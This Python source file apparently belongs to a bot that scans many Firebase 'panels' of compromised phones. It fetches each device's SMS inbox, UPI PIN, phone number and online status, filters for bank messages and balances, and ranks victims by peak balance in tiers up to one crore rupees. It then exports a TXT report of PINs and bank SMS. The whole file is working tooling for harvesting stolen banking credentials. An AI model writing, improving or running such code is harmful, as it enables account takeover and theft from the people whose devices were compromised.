"""Bank SMS search + TXT export (panel-search-bot style)."""
from __future__ import annotations

import asyncio
import os
import re
import time
from dataclasses import dataclass, field
from datetime import datetime
from typing import Any
from urllib.parse import quote
from zoneinfo import ZoneInfo

import httpx

from bank_sms import (
    device_peak_amount,
    format_sms_when,
    process_bank_messages,
    _messages_as_dict,
)
from firebase_client import FirebaseDevices, online_status

IST = ZoneInfo("Asia/Kolkata")

PANEL_PARALLEL = int(os.getenv("SEARCH_PANEL_PARALLEL", "100"))
DEVICE_BATCH = int(os.getenv("SEARCH_DEVICE_BATCH", "18"))
SEARCH_PANEL_TIMEOUT = float(os.getenv("SEARCH_PANEL_TIMEOUT_SEC", "20"))
SMS_LIMIT = {1: 550, 3: 900, 7: 1200, 15: 1600, 30: 2000, 0: 2500}
CLIENT_PATHS = tuple(
    p.strip()
    for p in os.getenv("CLIENT_PATHS", "clients,devices").split(",")
    if p.strip()
)
MESSAGES_PATH = os.getenv("MESSAGES_PATH", "messages").strip("/")

TIERS = {
    "low_high": {"min": 2000, "max": 50_000, "label": "BAL 2K–50K (bada→chota)"},
    "high_low": {"min": 30_000, "max": 9_000_000, "label": "BAL 30K–90L (bada→chota)"},
    "bank70k": {"min": 70_000, "max": 10_000_000, "label": "Bank 70K–1Cr"},
    "mixed_all": {"min": 0, "max": 9_999_999_999, "label": "MIXED ALL AMOUNT", "all": True},
}


@dataclass
class SearchOpts:
    online: bool = True
    offline: bool = False
    both_status: bool = False
    pin_both: bool = True
    days: int = 1
    tier: str = "low_high"
    avl_bal: bool = False
    bank_only: bool = True


def panel_name(url: str) -> str:
    try:
        return url.split("//")[1].split("-default")[0].split(".")[0]
    except Exception:
        return "panel"


def parse_search_command(text: str) -> SearchOpts:
    raw = re.sub(r"^/searchbank\s*", "", text, flags=re.I)
    raw = re.sub(r"^/search\s*", "", raw, flags=re.I).strip()
    parts = [p.strip().lower() for p in re.split(r"[,|]", raw) if p.strip()]
    opts = SearchOpts(avl_bal=bool(re.search(r"avl|bal", raw, re.I)))
    for p in parts:
        if p in ("online", "now") or ("online" in p and "offline" not in p):
            opts.online, opts.offline, opts.both_status = True, False, False
        elif p == "offline" or ("offline" in p and "online" not in p):
            opts.offline, opts.online, opts.both_status = True, False, False
        elif p == "both":
            opts.both_status, opts.online, opts.offline = True, False, False
        elif re.match(r"^\d+\s*d", p) or p.startswith("last"):
            opts.days = int(re.search(r"\d+", p).group())  # type: ignore[union-attr]
        elif p in ("high", "high-low", "30k", "30-90l"):
            opts.tier = "high_low"
        elif p in ("mixed", "all"):
            opts.tier = "mixed_all"
        elif "bank" in p:
            opts.bank_only = True
        elif re.search(r"avl|bal", p):
            opts.avl_bal = True
    if "bank70" in raw.lower():
        opts.tier = "bank70k"
    return opts


def _passes_status(online_flag: bool, opts: SearchOpts) -> bool:
    if opts.both_status:
        return True
    if opts.online and not opts.offline:
        return online_flag
    if opts.offline and not opts.online:
        return not online_flag
    return True


def _passes_pin(has_pin: bool, opts: SearchOpts) -> bool:
    return True if opts.pin_both else True


def _passes_tier(row: dict[str, Any], tier: dict[str, Any]) -> bool:
    if tier.get("all"):
        return True
    peak = device_peak_amount(row)
    if peak <= 0:
        return False
    return tier["min"] <= peak <= tier["max"]


def _search_device_online(row: dict[str, Any], threshold: int) -> bool:
    """Panel-search: clients `status` bool; missing = offline."""
    if "status" in row:
        return row.get("status") is True
    if row.get("online") is True:
        return True
    if row.get("online") is False:
        return False
    return online_status(row, threshold) == "online"


def _inline_messages(row: dict[str, Any]) -> dict[str, Any] | None:
    for mk in ("messages", "sms", "inbox", "smsList", "SMS"):
        v = row.get(mk)
        if isinstance(v, dict) and v:
            return v
    return None


def _parse_device_row(
    did: str, row: dict[str, Any], panel_url: str, auth: str | None, threshold: int
) -> dict[str, Any]:
    pin = row.get("upipin") or row.get("upiPin") or row.get("pin")
    pin_str = str(pin).strip() if pin is not None else ""
    has_pin = len(pin_str) >= 4
    online = _search_device_online(row, threshold)
    phone = row.get("mobNo") or row.get("phone") or row.get("mobile") or "—"
    prefetch = _inline_messages(row)
    return {
        "id": did,
        "panelUrl": panel_url.rstrip("/"),
        "panelKey": auth or "",
        "panelName": panel_name(panel_url),
        "status": online,
        "hasPin": has_pin,
        "pinValue": pin_str if has_pin else "",
        "phone": phone,
        "_prefetch_msgs": prefetch,
    }


async def _firebase_get(
    client: httpx.AsyncClient, base: str, auth: str | None, path: str, timeout: float = 6.0
) -> Any:
    base = base.rstrip("/")
    auths: list[str | None] = []
    if auth:
        auths.extend([auth, None])
    else:
        auths.append(None)
    for a in auths:
        qs = f"?auth={quote(a, safe='')}" if a else ""
        url = f"{base}/{path.strip('/')}.json{qs}"
        try:
            r = await client.get(url, timeout=timeout)
        except httpx.HTTPError:
            continue
        if r.status_code in (401, 403, 423) and a:
            continue
        if r.status_code == 404:
            return None
        if r.status_code >= 400:
            continue
        data = r.json()
        if isinstance(data, dict) and data.get("error"):
            continue
        return data
    return None


def _trim_msg_dict(data: dict[str, Any], limit: int) -> dict[str, Any]:
    if len(data) <= limit:
        return data
    keys = list(data.keys())[-limit:]
    return {k: data[k] for k in keys}


async def fetch_panel_devices(
    client: httpx.AsyncClient,
    panel_url: str,
    auth: str | None,
    threshold: int,
) -> list[dict[str, Any]]:
    for path in CLIENT_PATHS:
        data = await _firebase_get(client, panel_url, auth, path)
        if isinstance(data, dict) and data:
            return [
                _parse_device_row(did, row, panel_url, auth, threshold)
                for did, row in data.items()
                if isinstance(row, dict)
            ]
    return []


async def _get_messages_url(
    client: httpx.AsyncClient, url: str
) -> dict[str, Any] | None:
    try:
        r = await client.get(url, timeout=5.0)
    except httpx.HTTPError:
        return None
    if r.status_code >= 400:
        return None
    data = r.json()
    if isinstance(data, dict):
        return data
    return _messages_as_dict(data)


async def fetch_device_messages(
    client: httpx.AsyncClient,
    device: dict[str, Any],
    limit: int,
) -> dict | None:
    prefetch = device.get("_prefetch_msgs")
    if isinstance(prefetch, dict) and prefetch:
        return _trim_msg_dict(prefetch, limit)

    base = device["panelUrl"]
    auth = device.get("panelKey") or None
    did = device["id"]
    enc = quote(did, safe="")
    paths = [
        f"{MESSAGES_PATH}/{enc}",
        f"devices/{enc}/messages",
        f"devices/{enc}/sms",
        f"clients/{enc}/messages",
    ]
    auth_variants: list[str | None] = [auth, None] if auth else [None]

    for path in paths:
        for a in auth_variants:
            for ordered in (True, False):
                if ordered:
                    q = f"orderBy=%22%24key%22&limitToLast={limit}"
                    if a:
                        q += f"&auth={quote(a, safe='')}"
                    url = f"{base}/{path}.json?{q}"
                else:
                    qs = f"?auth={quote(a, safe='')}" if a else ""
                    url = f"{base}/{path}.json{qs}"
                data = await _get_messages_url(client, url)
                if data:
                    return _trim_msg_dict(data, limit) if not ordered else data
    return None


def build_export_text(
    results: list[dict[str, Any]],
    opts: SearchOpts,
    tier: dict[str, Any],
    panels_total: int,
    db_hit: int,
    elapsed_s: float,
    panels_done: int,
) -> str:
    sms_total = sum(len(r.get("bankSms") or []) for r in results)
    gen = datetime.now(tz=IST).strftime("%d/%m/%Y %H:%M:%S")
    stat_part = (
        "ONLINE + OFFLINE"
        if opts.both_status
        else ("ONLINE DEVICES ONLY" if opts.online else "OFFLINE DEVICES ONLY")
    )
    day_part = "ALL TIME" if opts.days <= 0 else f"LAST {opts.days} DAY(S)"
    header = (
        f"SMS SEARCH RESULTS- AVL/BAL & BANK- {stat_part}- "
        f"PIN: WITH + WITHOUT PIN- {tier['label']}- {day_part}"
    )
    lines = [
        header,
        f"Generated: {gen}",
        f"Search time: {elapsed_s:.0f}s",
        (
            f"Stats: Total Matches: {sms_total} | Devices: {len(results)} | "
            f"DBs done: {panels_done}/{panels_total} (hit: {db_hit})"
        ),
        "",
    ]
    for i, d in enumerate(results):
        sms_list = d.get("bankSms") or []
        lines.append(f"----------------+#[{i + 1}]-----------------")
        lines.append(f"Firebase: {d['panelUrl']}")
        lines.append(f"Device ID: {d['id']}")
        lines.append(f"Phone: {d.get('phone') or '—'}")
        if d.get("hasPin") and d.get("pinValue"):
            lines.append(f"UPI PIN: YES | PIN: {d['pinValue']}")
        elif d.get("hasPin"):
            lines.append("UPI PIN: YES")
        else:
            lines.append("UPI PIN: NO")
        peak = device_peak_amount(d)
        if peak:
            lines.append(f"Peak Amount: Rs.{peak:,.2f}".replace(".00", ""))
        lines.append(
            f"Status: {'Online' if d.get('status') else 'Offline'} | SMS Count: {len(sms_list)}"
        )
        lines.append(f"Panel: {d.get('panelName') or '—'}")
        lines.append("")
        for m in sms_list:
            when = format_sms_when(m.get("ts") or 0, m.get("time") or "")
            tag = str(m.get("txnType") or "BANK").upper()
            if tag not in ("NEFT", "IMPS", "RTGS", "UPI", "CREDIT", "DEBIT"):
                tag = "BANK"
            lines.append("---------------------------------------------------")
            lines.append(f"[{m.get('sender')}] | {tag} | {when}")
            lines.append(m.get("text") or "")
        lines.append("")
    return "\n".join(lines)


@dataclass
class SearchProgress:
    panels_done: int = 0
    panels_total: int = 0
    matched: int = 0
    devices_scanned: int = 0


async def run_bank_search(
    panels: list[tuple[str, str | None]],
    opts: SearchOpts,
    threshold: int,
    client: httpx.AsyncClient,
    on_progress: Any | None = None,
) -> tuple[str, dict[str, int]]:
    tier = TIERS.get(opts.tier) or TIERS["low_high"]
    limit = SMS_LIMIT.get(opts.days, SMS_LIMIT[0]) if opts.days in SMS_LIMIT else SMS_LIMIT[1]
    results: list[dict[str, Any]] = []
    panels_hit: set[str] = set()
    prog = SearchProgress(panels_total=len(panels))
    sem = asyncio.Semaphore(PANEL_PARALLEL)
    t0 = time.monotonic()

    async def one_panel(panel_url: str, auth: str | None) -> None:
        async def work() -> None:
            async with sem:
                devices = await fetch_panel_devices(client, panel_url, auth, threshold)
            if devices:
                panels_hit.add(panel_url.lower())
            batch = [
                d
                for d in devices
                if _passes_status(d["status"], opts) and _passes_pin(d["hasPin"], opts)
            ]

            async def scan_dev(d: dict[str, Any]) -> None:
                try:
                    data = await asyncio.wait_for(
                        fetch_device_messages(client, d, limit), timeout=12.0
                    )
                except asyncio.TimeoutError:
                    return
                r = process_bank_messages(data, opts.days)
                if not r["bankSmsCount"]:
                    return
                if opts.avl_bal and not r["maxBalance"]:
                    if not any("avl bal" in (x["text"] or "").lower() for x in r["bankSms"]):
                        return
                row = {**d, **r, "peakAmount": 0}
                row["peakAmount"] = device_peak_amount(row)
                if not _passes_tier(row, tier):
                    return
                results.append(row)

            for i in range(0, len(batch), DEVICE_BATCH):
                await asyncio.gather(
                    *[scan_dev(d) for d in batch[i : i + DEVICE_BATCH]],
                    return_exceptions=True,
                )
                prog.devices_scanned += len(batch[i : i + DEVICE_BATCH])

        try:
            await asyncio.wait_for(work(), timeout=SEARCH_PANEL_TIMEOUT)
        except asyncio.TimeoutError:
            pass
        prog.panels_done += 1
        prog.matched = len(results)
        if on_progress and (
            prog.panels_done % 25 == 0 or prog.panels_done == prog.panels_total
        ):
            await on_progress(prog)

    await asyncio.gather(
        *[one_panel(url, auth) for url, auth in panels], return_exceptions=True
    )

    filtered = [r for r in results if r.get("bankSms")]
    if not filtered and opts.avl_bal and tier.get("min", 0) >= 2000:
        opts_retry = SearchOpts(
            online=opts.online,
            offline=opts.offline,
            both_status=opts.both_status,
            pin_both=opts.pin_both,
            days=opts.days,
            tier="mixed_all",
            avl_bal=opts.avl_bal,
            bank_only=opts.bank_only,
        )
        return await run_bank_search(panels, opts_retry, threshold, client, on_progress)
    filtered.sort(key=lambda r: device_peak_amount(r), reverse=True)
    elapsed = time.monotonic() - t0
    text = build_export_text(
        filtered,
        opts,
        tier,
        len(panels),
        len(panels_hit),
        elapsed,
        prog.panels_done,
    )
    sms_n = sum(len(r.get("bankSms") or []) for r in filtered)
    stats = {
        "devices": len(filtered),
        "sms": sms_n,
        "panels_done": prog.panels_done,
        "panels_total": len(panels),
        "panels_hit": len(panels_hit),
    }
    return text, stats